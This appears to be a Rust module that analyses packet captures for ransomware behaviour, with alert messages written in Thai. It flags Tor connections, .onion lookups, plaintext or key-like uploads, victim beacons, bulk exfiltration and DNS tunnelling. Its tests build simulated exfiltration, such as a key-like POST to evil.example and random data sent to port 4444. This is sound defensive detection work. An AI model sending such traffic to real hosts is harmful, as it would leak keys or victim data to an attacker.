//! Offline packet-capture analysis (pcap / pcapng from Wireshark, tcpdump, dumpcap).
//!
//! Focus: outbound traffic a ransomware sample produces when it reports its
//! victim ID / encryption key to the operator, and pre-encryption data theft.
//! TLS payloads cannot be decrypted, so for encrypted traffic only metadata
//! (destination, SNI, timing, volume) is analyzed.
use std::collections::HashMap;
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr, SocketAddr};
use thiserror::Error;

#[derive(Debug, Error, PartialEq, Eq)]
pub enum PcapError {
    #[error("not a pcap/pcapng file")]
    UnknownFormat,
    #[error("capture file is truncated or malformed")]
    Malformed,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Severity { Info, Medium, High }

#[derive(Debug, Clone, PartialEq)]
pub struct NetAlert {
    /// Seconds since the Unix epoch (capture timestamp).
    pub ts: f64,
    pub severity: Severity,
    pub rule: &'static str,
    pub detail: String,
    pub flow: Option<(SocketAddr, SocketAddr)>,
}

#[derive(Debug, Clone, PartialEq)]
pub struct Flow {
    pub proto: &'static str,
    /// Side that sent the first packet (normally the client / victim).
    pub client: SocketAddr,
    pub server: SocketAddr,
    pub first_ts: f64,
    pub last_ts: f64,
    pub packets: u64,
    pub bytes_out: u64,
    pub bytes_in: u64,
    pub sni: Option<String>,
    pub http: Option<String>,
    out_sample: Vec<u8>,
}

#[derive(Debug, Clone, PartialEq)]
pub struct DnsQuery { pub ts: f64, pub name: String, pub qtype: u16, pub client: IpAddr }

#[derive(Debug, Clone, PartialEq, Default)]
pub struct PcapAnalysis {
    pub packets: u64,
    pub flows: Vec<Flow>,
    pub dns: Vec<DnsQuery>,
    pub alerts: Vec<NetAlert>,
}

const TOR_PORTS: &[u16] = &[9001, 9030, 9040, 9050, 9051, 9150];
const SAMPLE_LIMIT: usize = 16 * 1024;
const EXFIL_BYTES: u64 = 20 * 1024 * 1024;

pub fn analyze_pcap(data: &[u8]) -> Result<PcapAnalysis, PcapError> {
    let mut st = State::default();
    match data.get(..4) {
        Some([0xd4, 0xc3, 0xb2, 0xa1]) | Some([0x4d, 0x3c, 0xb2, 0xa1]) => read_pcap(data, true, &mut st)?,
        Some([0xa1, 0xb2, 0xc3, 0xd4]) | Some([0xa1, 0xb2, 0x3c, 0x4d]) => read_pcap(data, false, &mut st)?,
        Some([0x0a, 0x0d, 0x0d, 0x0a]) => read_pcapng(data, &mut st)?,
        _ => return Err(PcapError::UnknownFormat),
    }
    Ok(st.finish())
}

// ---------------------------------------------------------------- containers

fn rd16(d: &[u8], o: usize, le: bool) -> Result<u16, PcapError> {
    let b: [u8; 2] = d.get(o..o + 2).ok_or(PcapError::Malformed)?.try_into().unwrap();
    Ok(if le { u16::from_le_bytes(b) } else { u16::from_be_bytes(b) })
}
fn rd32(d: &[u8], o: usize, le: bool) -> Result<u32, PcapError> {
    let b: [u8; 4] = d.get(o..o + 4).ok_or(PcapError::Malformed)?.try_into().unwrap();
    Ok(if le { u32::from_le_bytes(b) } else { u32::from_be_bytes(b) })
}

fn read_pcap(d: &[u8], le: bool, st: &mut State) -> Result<(), PcapError> {
    let nano = matches!(d[..4], [0x4d, 0x3c, 0xb2, 0xa1] | [0xa1, 0xb2, 0x3c, 0x4d]);
    let link = rd32(d, 20, le)? & 0xffff;
    let mut o = 24;
    while o + 16 <= d.len() {
        let sec = rd32(d, o, le)? as f64;
        let frac = rd32(d, o + 4, le)? as f64;
        let incl = rd32(d, o + 8, le)? as usize;
        let pkt = d.get(o + 16..o + 16 + incl).ok_or(PcapError::Malformed)?;
        st.packet(sec + frac / if nano { 1e9 } else { 1e6 }, link, pkt);
        o += 16 + incl;
    }
    Ok(())
}

fn read_pcapng(d: &[u8], st: &mut State) -> Result<(), PcapError> {
    let mut le = true;
    let mut ifaces: Vec<(u32, f64)> = vec![]; // (link type, ticks per second)
    let mut o = 0;
    while o + 12 <= d.len() {
        if d[o..o + 4] == [0x0a, 0x0d, 0x0d, 0x0a] {
            le = match d.get(o + 8..o + 12) {
                Some([0x4d, 0x3c, 0x2b, 0x1a]) => true,
                Some([0x1a, 0x2b, 0x3c, 0x4d]) => false,
                _ => return Err(PcapError::Malformed),
            };
            ifaces.clear();
        }
        let typ = rd32(d, o, le)?;
        let len = rd32(d, o + 4, le)? as usize;
        if len < 12 || len % 4 != 0 { return Err(PcapError::Malformed); }
        let blk = d.get(o..o + len).ok_or(PcapError::Malformed)?;
        match typ {
            1 => {
                let link = u32::from(rd16(blk, 8, le)?);
                let mut tps = 1e6;
                let mut p = 16;
                while p + 4 <= len - 4 {
                    let code = rd16(blk, p, le)?;
                    let olen = rd16(blk, p + 2, le)? as usize;
                    if code == 0 { break; }
                    if code == 9 && olen >= 1 {
                        let v = blk[p + 4];
                        tps = if v & 0x80 != 0 { 2f64.powi(i32::from(v & 0x7f)) } else { 10f64.powi(i32::from(v)) };
                    }
                    p += 4 + olen.div_ceil(4) * 4;
                }
                ifaces.push((link, tps));
            }
            6 => {
                let iface = rd32(blk, 8, le)? as usize;
                let ts = (u64::from(rd32(blk, 12, le)?) << 32) | u64::from(rd32(blk, 16, le)?);
                let cap = rd32(blk, 20, le)? as usize;
                let pkt = blk.get(28..28 + cap).ok_or(PcapError::Malformed)?;
                let (link, tps) = *ifaces.get(iface).ok_or(PcapError::Malformed)?;
                st.packet(ts as f64 / tps, link, pkt);
            }
            3 => {
                let orig = rd32(blk, 8, le)? as usize;
                let cap = orig.min(len.saturating_sub(16));
                let pkt = blk.get(12..12 + cap).ok_or(PcapError::Malformed)?;
                let link = ifaces.first().map_or(1, |i| i.0);
                st.packet(0.0, link, pkt);
            }
            _ => {}
        }
        o += len;
    }
    Ok(())
}

// ---------------------------------------------------------------- packet decoding

#[derive(Default)]
struct State {
    packets: u64,
    flows: HashMap<(u8, SocketAddr, SocketAddr), Flow>,
    order: Vec<(u8, SocketAddr, SocketAddr)>,
    dns: Vec<DnsQuery>,
    alerts: Vec<NetAlert>,
}

impl State {
    fn packet(&mut self, ts: f64, link: u32, pkt: &[u8]) {
        self.packets += 1;
        let ip = match link {
            1 => ethernet(pkt),
            101 | 228 | 229 => Some(pkt),
            0 | 108 => pkt.get(4..),
            113 => pkt.get(16..),
            276 => pkt.get(20..),
            _ => None,
        };
        if let Some(ip) = ip { self.ip(ts, ip); }
    }

    fn ip(&mut self, ts: f64, d: &[u8]) {
        let Some(&v) = d.first() else { return };
        let (src, dst, proto, payload) = match v >> 4 {
            4 => {
                if d.len() < 20 { return; }
                let ihl = usize::from(d[0] & 0x0f) * 4;
                let total = usize::from(u16::from_be_bytes([d[2], d[3]])).min(d.len());
                if u16::from_be_bytes([d[6], d[7]]) & 0x1fff != 0 || ihl < 20 || total < ihl { return; } // non-first fragment
                (IpAddr::V4(Ipv4Addr::new(d[12], d[13], d[14], d[15])), IpAddr::V4(Ipv4Addr::new(d[16], d[17], d[18], d[19])), d[9], &d[ihl..total])
            }
            6 => {
                if d.len() < 40 { return; }
                let mut next = d[6];
                let mut off = 40;
                for _ in 0..4 {
                    if !matches!(next, 0 | 43 | 44 | 60) { break; }
                    let Some(h) = d.get(off..off + 8) else { return };
                    if next == 44 && u16::from_be_bytes([h[2], h[3]]) & 0xfff8 != 0 { return; }
                    next = h[0];
                    off += if next == 44 { 8 } else { (usize::from(h[1]) + 1) * 8 };
                }
                let s: [u8; 16] = d[8..24].try_into().unwrap();
                let t: [u8; 16] = d[24..40].try_into().unwrap();
                let Some(p) = d.get(off..) else { return };
                (IpAddr::V6(Ipv6Addr::from(s)), IpAddr::V6(Ipv6Addr::from(t)), next, p)
            }
            _ => return,
        };
        match proto {
            6 if payload.len() >= 20 => {
                let off = usize::from(payload[12] >> 4) * 4;
                let Some(data) = payload.get(off..) else { return };
                let sp = u16::from_be_bytes([payload[0], payload[1]]);
                let dp = u16::from_be_bytes([payload[2], payload[3]]);
                let syn_only = payload[13] & 0x12 == 0x02;
                self.segment(ts, 6, SocketAddr::new(src, sp), SocketAddr::new(dst, dp), data, syn_only);
            }
            17 if payload.len() >= 8 => {
                let sp = u16::from_be_bytes([payload[0], payload[1]]);
                let dp = u16::from_be_bytes([payload[2], payload[3]]);
                let data = &payload[8..];
                if dp == 53 { self.dns_query(ts, src, data); }
                self.segment(ts, 17, SocketAddr::new(src, sp), SocketAddr::new(dst, dp), data, false);
            }
            _ => {}
        }
    }

    fn segment(&mut self, ts: f64, proto: u8, src: SocketAddr, dst: SocketAddr, data: &[u8], syn_only: bool) {
        let fwd = (proto, src, dst);
        let rev = (proto, dst, src);
        let (key, outbound) = if self.flows.contains_key(&fwd) {
            (fwd, true)
        } else if self.flows.contains_key(&rev) {
            (rev, false)
        } else {
            // A SYN identifies the client; otherwise assume the lower port is the server.
            let client_is_src = syn_only || src.port() > dst.port() || proto == 17;
            let (c, s) = if client_is_src { (src, dst) } else { (dst, src) };
            let key = (proto, c, s);
            self.flows.insert(key, Flow {
                proto: if proto == 6 { "TCP" } else { "UDP" },
                client: c, server: s, first_ts: ts, last_ts: ts, packets: 0, bytes_out: 0, bytes_in: 0,
                sni: None, http: None, out_sample: vec![],
            });
            self.order.push(key);
            (key, client_is_src)
        };
        let f = self.flows.get_mut(&key).expect("flow inserted");
        f.packets += 1;
        f.last_ts = ts;
        if outbound {
            f.bytes_out += data.len() as u64;
            if f.out_sample.len() < SAMPLE_LIMIT {
                let take = (SAMPLE_LIMIT - f.out_sample.len()).min(data.len());
                f.out_sample.extend_from_slice(&data[..take]);
            }
        } else {
            f.bytes_in += data.len() as u64;
        }
    }

    fn dns_query(&mut self, ts: f64, client: IpAddr, d: &[u8]) {
        if d.len() < 12 || d[2] & 0x80 != 0 || u16::from_be_bytes([d[4], d[5]]) == 0 { return; }
        let mut o = 12;
        let mut labels = vec![];
        while let Some(&n) = d.get(o) {
            if n == 0 || n & 0xc0 != 0 || labels.len() > 127 { break; }
            let Some(l) = d.get(o + 1..o + 1 + usize::from(n)) else { return };
            labels.push(String::from_utf8_lossy(l).into_owned());
            o += 1 + usize::from(n);
        }
        let qtype = d.get(o + 1..o + 3).map_or(0, |b| u16::from_be_bytes([b[0], b[1]]));
        if !labels.is_empty() { self.dns.push(DnsQuery { ts, name: labels.join("."), qtype, client }); }
    }

    fn finish(mut self) -> PcapAnalysis {
        let mut flows: Vec<Flow> = self.order.iter().filter_map(|k| self.flows.remove(k)).collect();
        for f in &mut flows {
            let sample = std::mem::take(&mut f.out_sample);
            f.sni = tls_sni(&sample);
            f.http = http_request_line(&sample);
            flow_alerts(f, &sample, &mut self.alerts);
        }
        dns_alerts(&self.dns, &mut self.alerts);
        self.alerts.sort_by(|a, b| b.severity.cmp(&a.severity).then(a.ts.total_cmp(&b.ts)));
        PcapAnalysis { packets: self.packets, flows, dns: self.dns, alerts: self.alerts }
    }
}

fn ethernet(p: &[u8]) -> Option<&[u8]> {
    let mut et = u16::from_be_bytes([*p.get(12)?, *p.get(13)?]);
    let mut off = 14;
    while et == 0x8100 || et == 0x88a8 {
        et = u16::from_be_bytes([*p.get(off + 2)?, *p.get(off + 3)?]);
        off += 4;
    }
    matches!(et, 0x0800 | 0x86dd).then(|| p.get(off..)).flatten()
}

// ---------------------------------------------------------------- application layer

fn tls_sni(s: &[u8]) -> Option<String> {
    // TLS record (0x16 handshake) -> ClientHello (type 1)
    if s.len() < 43 || s[0] != 0x16 || s[1] != 0x03 || s[5] != 0x01 { return None; }
    let mut o = 9 + 2 + 32; // record hdr(5) + hs hdr(4) + version + random
    o += 1 + usize::from(*s.get(o)?); // session id
    o += 2 + usize::from(u16::from_be_bytes([*s.get(o)?, *s.get(o + 1)?])); // cipher suites
    o += 1 + usize::from(*s.get(o)?); // compression
    let ext_end = o + 2 + usize::from(u16::from_be_bytes([*s.get(o)?, *s.get(o + 1)?]));
    o += 2;
    while o + 4 <= ext_end.min(s.len()) {
        let typ = u16::from_be_bytes([s[o], s[o + 1]]);
        let len = usize::from(u16::from_be_bytes([s[o + 2], s[o + 3]]));
        if typ == 0 {
            let name_len = usize::from(u16::from_be_bytes([*s.get(o + 7)?, *s.get(o + 8)?]));
            return s.get(o + 9..o + 9 + name_len).map(|n| String::from_utf8_lossy(n).into_owned());
        }
        o += 4 + len;
    }
    None
}

fn http_request_line(s: &[u8]) -> Option<String> {
    const METHODS: &[&[u8]] = &[b"GET ", b"POST ", b"PUT ", b"HEAD ", b"PATCH ", b"DELETE ", b"OPTIONS "];
    if !METHODS.iter().any(|m| s.starts_with(m)) { return None; }
    let line_end = s.iter().take(2048).position(|&b| b == b'\r' || b == b'\n')?;
    let line = String::from_utf8_lossy(&s[..line_end]).into_owned();
    let host = find_header(s, "host").unwrap_or_default();
    Some(if host.is_empty() { line } else { format!("{line} (Host: {host})") })
}

fn find_header(s: &[u8], name: &str) -> Option<String> {
    let head_end = find(s, b"\r\n\r\n").unwrap_or(s.len().min(8192));
    String::from_utf8_lossy(&s[..head_end]).lines().find_map(|l| {
        let (k, v) = l.split_once(':')?;
        k.trim().eq_ignore_ascii_case(name).then(|| v.trim().to_string())
    })
}

fn find(h: &[u8], n: &[u8]) -> Option<usize> { h.windows(n.len()).position(|w| w == n) }

/// Shannon entropy normalized to the maximum achievable for this sample's
/// length and alphabet (hex / base64 / binary), so short keys and
/// base64-encoded keys are scored fairly. Returns 0..=1.
pub fn key_likeness(b: &[u8]) -> f64 {
    if b.len() < 16 { return 0.0; }
    let mut counts = [0u32; 256];
    for &x in b { counts[usize::from(x)] += 1; }
    let n = b.len() as f64;
    let h: f64 = counts.iter().filter(|&&c| c > 0).map(|&c| { let p = f64::from(c) / n; -p * p.log2() }).sum();
    let alphabet = if b.iter().all(u8::is_ascii_hexdigit) {
        16.0
    } else if b.iter().all(|c| c.is_ascii_alphanumeric() || matches!(c, b'+' | b'/' | b'=' | b'-' | b'_')) {
        64.0
    } else {
        256.0
    };
    h / n.min(alphabet).log2()
}

fn flow_alerts(f: &Flow, sample: &[u8], out: &mut Vec<NetAlert>) {
    let pair = Some((f.client, f.server));
    let mut push = |severity, rule, detail: String| out.push(NetAlert { ts: f.first_ts, severity, rule, detail, flow: pair });
    let sp = f.server.port();

    if TOR_PORTS.contains(&sp) {
        push(Severity::High, "tor-connection", format!("เชื่อมต่อพอร์ต Tor {} — ransomware มักใช้ Tor ติดต่อเครื่องคนร้าย", sp));
    }
    if f.sni.as_deref().is_some_and(|s| s.ends_with(".onion")) {
        push(Severity::High, "onion-sni", format!("TLS ไปยัง {}", f.sni.as_deref().unwrap_or_default()));
    }
    if f.proto == "TCP" && sample.first() == Some(&0x16) && f.sni.is_none() && sp != 443 {
        push(Severity::Medium, "tls-no-sni", format!("TLS ไปยัง IP ตรงๆ พอร์ต {sp} โดยไม่มี SNI"));
    }
    if let Some(req) = &f.http {
        let upper = req.to_ascii_uppercase();
        let body = find(sample, b"\r\n\r\n").map(|i| &sample[i + 4..]).unwrap_or(&[]);
        let lower = String::from_utf8_lossy(&sample[..sample.len().min(SAMPLE_LIMIT)]).to_ascii_lowercase();
        if lower.contains("-----begin") && lower.contains("key-----") {
            push(Severity::High, "plaintext-key-upload", format!("ส่งกุญแจเข้ารหัส (PEM) ออกทาง HTTP ไม่เข้ารหัส: {req}"));
        } else if (upper.starts_with("POST") || upper.starts_with("PUT")) && body.len() >= 32 && key_likeness(body) >= 0.85 {
            push(Severity::High, "keylike-http-upload", format!("POST/PUT ข้อมูลสุ่มคล้ายกุญแจ {} bytes: {req}", body.len()));
        } else if ["key=", "pubkey", "victim", "uid=", "machine_id", "hwid"].iter().any(|k| lower.contains(k)) && (upper.starts_with("POST") || upper.contains('?')) {
            push(Severity::Medium, "victim-beacon", format!("HTTP ที่มีพารามิเตอร์ระบุเหยื่อ/กุญแจ: {req}"));
        }
    } else if f.proto == "TCP" && sample.first() != Some(&0x16) && ![80, 443, 22, 25, 587, 993, 995, 3389, 445, 139].contains(&sp) {
        let first = &sample[..sample.len().min(4096)];
        if first.len() >= 32 && key_likeness(first) >= 0.9 {
            push(Severity::Medium, "keylike-custom-protocol", format!("ส่งข้อมูลสุ่ม {} bytes ผ่านโปรโตคอลไม่รู้จัก พอร์ต {sp} — อาจเป็นการส่งกุญแจ", first.len()));
        }
    }
    if f.bytes_out >= EXFIL_BYTES && f.bytes_out > f.bytes_in.saturating_mul(10) {
        push(Severity::High, "large-upload", format!("ส่งข้อมูลออก {:.1} MiB (รับเข้า {:.1} MiB) — อาจเป็นการขโมยข้อมูลก่อนเข้ารหัส", f.bytes_out as f64 / 1048576.0, f.bytes_in as f64 / 1048576.0));
    }
}

fn dns_alerts(dns: &[DnsQuery], out: &mut Vec<NetAlert>) {
    for q in dns {
        let name = q.name.to_ascii_lowercase();
        if name.ends_with(".onion") {
            out.push(NetAlert { ts: q.ts, severity: Severity::High, rule: "onion-dns", detail: format!("DNS ถามหา {name}"), flow: None });
        } else if let Some(longest) = name.split('.').max_by_key(|l| l.len()) {
            if longest.len() >= 40 && key_likeness(longest.as_bytes()) >= 0.8 {
                out.push(NetAlert { ts: q.ts, severity: Severity::Medium, rule: "dns-tunnel", detail: format!("โดเมนยาวและสุ่มผิดปกติ (อาจซ่อนข้อมูลใน DNS): {name}"), flow: None });
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ipv4_tcp(src: [u8; 4], sp: u16, dst: [u8; 4], dp: u16, flags: u8, payload: &[u8]) -> Vec<u8> {
        let mut tcp = vec![0u8; 20];
        tcp[0..2].copy_from_slice(&sp.to_be_bytes());
        tcp[2..4].copy_from_slice(&dp.to_be_bytes());
        tcp[12] = 5 << 4;
        tcp[13] = flags;
        tcp.extend_from_slice(payload);
        ipv4(src, dst, 6, &tcp)
    }
    fn ipv4_udp(src: [u8; 4], sp: u16, dst: [u8; 4], dp: u16, payload: &[u8]) -> Vec<u8> {
        let mut udp = vec![0u8; 8];
        udp[0..2].copy_from_slice(&sp.to_be_bytes());
        udp[2..4].copy_from_slice(&dp.to_be_bytes());
        udp.extend_from_slice(payload);
        ipv4(src, dst, 17, &udp)
    }
    fn ipv4(src: [u8; 4], dst: [u8; 4], proto: u8, l4: &[u8]) -> Vec<u8> {
        let mut ip = vec![0u8; 20];
        ip[0] = 0x45;
        ip[2..4].copy_from_slice(&((20 + l4.len()) as u16).to_be_bytes());
        ip[9] = proto;
        ip[12..16].copy_from_slice(&src);
        ip[16..20].copy_from_slice(&dst);
        ip.extend_from_slice(l4);
        let mut eth = vec![0u8; 12];
        eth.extend_from_slice(&0x0800u16.to_be_bytes());
        eth.extend_from_slice(&ip);
        eth
    }
    fn pcap(frames: &[Vec<u8>]) -> Vec<u8> {
        let mut d = vec![0xd4, 0xc3, 0xb2, 0xa1, 2, 0, 4, 0];
        d.extend_from_slice(&[0; 8]);
        d.extend_from_slice(&65535u32.to_le_bytes());
        d.extend_from_slice(&1u32.to_le_bytes());
        for (i, f) in frames.iter().enumerate() {
            d.extend_from_slice(&(1_700_000_000u32 + i as u32).to_le_bytes());
            d.extend_from_slice(&0u32.to_le_bytes());
            d.extend_from_slice(&(f.len() as u32).to_le_bytes());
            d.extend_from_slice(&(f.len() as u32).to_le_bytes());
            d.extend_from_slice(f);
        }
        d
    }
    fn pcapng(frames: &[Vec<u8>]) -> Vec<u8> {
        let mut d = vec![];
        let block = |d: &mut Vec<u8>, typ: u32, body: &[u8]| {
            let mut b = body.to_vec();
            while b.len() % 4 != 0 { b.push(0); }
            let len = (12 + b.len()) as u32;
            d.extend_from_slice(&typ.to_le_bytes());
            d.extend_from_slice(&len.to_le_bytes());
            d.extend_from_slice(&b);
            d.extend_from_slice(&len.to_le_bytes());
        };
        let mut shb = vec![0x4d, 0x3c, 0x2b, 0x1a, 1, 0, 0, 0];
        shb.extend_from_slice(&u64::MAX.to_le_bytes());
        block(&mut d, 0x0a0d0d0a, &shb);
        let mut idb = vec![1, 0, 0, 0];
        idb.extend_from_slice(&0u32.to_le_bytes());
        block(&mut d, 1, &idb);
        for f in frames {
            let mut epb = vec![0u8; 20];
            let ts: u64 = 1_700_000_000_000_000;
            epb[4..8].copy_from_slice(&((ts >> 32) as u32).to_le_bytes());
            epb[8..12].copy_from_slice(&(ts as u32).to_le_bytes());
            epb[12..16].copy_from_slice(&(f.len() as u32).to_le_bytes());
            epb[16..20].copy_from_slice(&(f.len() as u32).to_le_bytes());
            epb.extend_from_slice(f);
            block(&mut d, 6, &epb);
        }
        d
    }
    fn random(n: usize) -> Vec<u8> {
        let mut s: u64 = 0x1234_5678_9abc_def1;
        (0..n).map(|_| { s ^= s << 13; s ^= s >> 7; s ^= s << 17; (s >> 32) as u8 }).collect()
    }
    fn dns_q(name: &str) -> Vec<u8> {
        let mut d = vec![0x12, 0x34, 0x01, 0x00, 0, 1, 0, 0, 0, 0, 0, 0];
        for l in name.split('.') { d.push(l.len() as u8); d.extend_from_slice(l.as_bytes()); }
        d.extend_from_slice(&[0, 0, 1, 0, 1]);
        d
    }

    const VICTIM: [u8; 4] = [192, 168, 1, 50];
    const C2: [u8; 4] = [203, 0, 113, 9];

    #[test]
    fn detects_key_upload_over_plain_http() {
        let key = random(256);
        let b64: String = key.iter().map(|b| (b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/")[usize::from(b % 64)] as char).collect();
        let req = format!("POST /gate.php HTTP/1.1\r\nHost: evil.example\r\nContent-Length: {}\r\n\r\n{b64}", b64.len());
        let cap = pcap(&[
            ipv4_tcp(VICTIM, 50000, C2, 80, 0x02, &[]),
            ipv4_tcp(C2, 80, VICTIM, 50000, 0x12, &[]),
            ipv4_tcp(VICTIM, 50000, C2, 80, 0x18, req.as_bytes()),
            ipv4_tcp(C2, 80, VICTIM, 50000, 0x18, b"HTTP/1.1 200 OK\r\n\r\n"),
        ]);
        let a = analyze_pcap(&cap).unwrap();
        assert_eq!(a.packets, 4);
        assert_eq!(a.flows.len(), 1);
        let f = &a.flows[0];
        assert_eq!(f.client.to_string(), "192.168.1.50:50000");
        assert_eq!(f.bytes_out, req.len() as u64);
        assert!(f.http.as_deref().unwrap().contains("POST /gate.php") && f.http.as_deref().unwrap().contains("evil.example"));
        assert!(a.alerts.iter().any(|x| x.rule == "keylike-http-upload" && x.severity == Severity::High), "{:?}", a.alerts);
    }

    #[test]
    fn detects_pem_key_tor_onion_and_custom_protocol() {
        let pem = b"POST /k HTTP/1.1\r\nHost: x\r\n\r\n-----BEGIN PUBLIC KEY-----\nMIIBIjAN...\n-----END PUBLIC KEY-----\n";
        let cap = pcapng(&[
            ipv4_tcp(VICTIM, 50001, C2, 8080, 0x02, &[]),
            ipv4_tcp(VICTIM, 50001, C2, 8080, 0x18, pem),
            ipv4_tcp(VICTIM, 50002, C2, 9001, 0x02, &[]),
            ipv4_udp(VICTIM, 53000, [8, 8, 8, 8], 53, &dns_q("abcdefghijklmnop.onion")),
            ipv4_tcp(VICTIM, 50003, C2, 4444, 0x02, &[]),
            ipv4_tcp(VICTIM, 50003, C2, 4444, 0x18, &random(512)),
        ]);
        let a = analyze_pcap(&cap).unwrap();
        let rules: Vec<_> = a.alerts.iter().map(|x| x.rule).collect();
        for r in ["plaintext-key-upload", "tor-connection", "onion-dns", "keylike-custom-protocol"] {
            assert!(rules.contains(&r), "missing {r}: {rules:?}");
        }
        assert_eq!(a.dns[0].name, "abcdefghijklmnop.onion");
        assert_eq!(a.alerts[0].severity, Severity::High);
    }

    #[test]
    fn extracts_tls_sni_and_ignores_normal_https() {
        // Minimal ClientHello with SNI "example.com"
        let name = b"example.com";
        let mut ext = vec![0, 0];
        let sni_list_len = (3 + name.len()) as u16;
        ext.extend_from_slice(&(sni_list_len + 2).to_be_bytes());
        ext.extend_from_slice(&sni_list_len.to_be_bytes());
        ext.push(0);
        ext.extend_from_slice(&(name.len() as u16).to_be_bytes());
        ext.extend_from_slice(name);
        let mut hello = vec![0x03, 0x03];
        hello.extend_from_slice(&[0u8; 32]);
        hello.push(0); // session id
        hello.extend_from_slice(&[0, 2, 0x13, 0x01]); // one cipher suite
        hello.extend_from_slice(&[1, 0]); // compression
        hello.extend_from_slice(&(ext.len() as u16).to_be_bytes());
        hello.extend_from_slice(&ext);
        let mut hs = vec![1, 0];
        hs.extend_from_slice(&(hello.len() as u16).to_be_bytes());
        hs.extend_from_slice(&hello);
        let mut rec = vec![0x16, 0x03, 0x01];
        rec.extend_from_slice(&(hs.len() as u16).to_be_bytes());
        rec.extend_from_slice(&hs);
        let a = analyze_pcap(&pcap(&[ipv4_tcp(VICTIM, 50010, C2, 443, 0x18, &rec)])).unwrap();
        assert_eq!(a.flows[0].sni.as_deref(), Some("example.com"));
        assert!(a.alerts.is_empty(), "{:?}", a.alerts);
    }

    #[test]
    fn key_likeness_scores() {
        assert!(key_likeness(&random(256)) > 0.9);
        assert!(key_likeness(b"0123456789abcdef0123456789abcdef") > 0.9); // hex
        assert!(key_likeness(b"hello hello hello hello hello hello") < 0.6);
        assert_eq!(key_likeness(b"short"), 0.0);
    }

    #[test]
    fn rejects_garbage() {
        assert_eq!(analyze_pcap(b"nope nope"), Err(PcapError::UnknownFormat));
        let mut cap = pcap(&[ipv4_tcp(VICTIM, 1, C2, 2, 0x02, &[])]);
        cap.truncate(cap.len() - 5);
        assert_eq!(analyze_pcap(&cap), Err(PcapError::Malformed));
    }

}
